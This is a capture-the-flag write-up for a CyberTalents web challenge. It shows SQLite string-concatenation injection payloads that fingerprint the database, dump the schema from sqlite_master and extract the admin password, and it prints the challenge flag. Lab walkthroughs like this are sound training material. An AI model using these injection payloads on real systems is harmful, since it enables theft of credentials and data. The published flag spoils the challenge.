# Share the Ideas — CyberTalents Writeup

**Challenge:** Share the Ideas  
**Category:** Web Security  
**Difficulty:** Medium  
**Points:** 100  
**Solves:** 5453  
**Platform:** CyberTalents  
**Writeup by:** zham  
**Flag:** flag245698  

---

## Description

*"Can you reveal the admin password?"*

## Solution

### Step 1: Open the Challenge

The challenge link opens a simple social platform where users can register, login, and share ideas. The page displays posts in a "Latest" feed.

### Step 2: Register and Login

I registered a normal account to access the Share feature:

- **Username:** `hh`
- **Email:** `jj@ww.com`
- **Password:** `test`
After logging in, the textarea to share ideas became available.

### Step 3: Identify the Database Type

I tested the idea field for SQL injection using SQLite's string concatenation operator `||`. I shared this payload:

```bash
     
xx' || (select sqlite_version() );--    
     
```

The Latest feed returned: `xx3.11.0`

The `xx` is from our payload prefix and `3.11.0` is the SQLite version — confirming the backend is **SQLite** and the field is injectable.

### Step 4: Dump the Database Schema

To find the table structure, I used `sqlite_master` which stores the schema in SQLite:

```bash
     
xx' || (select sql from sqlite_master );--    
     
```

The feed returned:

```bash
     
xxCREATE TABLE "xde43_users" ( "id" int(10) NOT NULL, "name" varchar(255) NOT NULL,     
"email" varchar(255) NOT NULL, "password" varchar(255) NOT NULL, "role" varchar(100) DEFAULT NULL )    
     
```

This revealed:

- **Table:** `xde43_users`
- **Columns:** `id`, `name`, `email`, `password`, `role`
### Step 5: Extract the Admin Password

With the table and column names known, I queried the admin's password directly. Note: SQLite subqueries must return a single column, so `name,password` together throws an error. Using just `password` works:

```bash
     
xx' || (select password from xde43_users where role='admin' );--    
     
```

The Latest feed returned: `xxflag245698`

The `xx` prefix came from our payload, so removing it gives the actual flag.

### Step 6: Submit the Flag

Submitted `xxflag245698` — **Wrong**.
Removed the `xx` prefix and submitted `flag245698` — **Correct!**

## Key Takeaways

This challenge demonstrates **SQLite String Concatenation Injection**. The idea textarea concatenated user input directly into a SQL query without sanitization. Using SQLite's `||` operator and subqueries, it was possible to extract data from the database. The key steps were identifying the database type via `sqlite_version()`, enumerating the schema via `sqlite_master`, and finally dumping the admin password.

## Flag

```bash
     
flag245698    
     
```
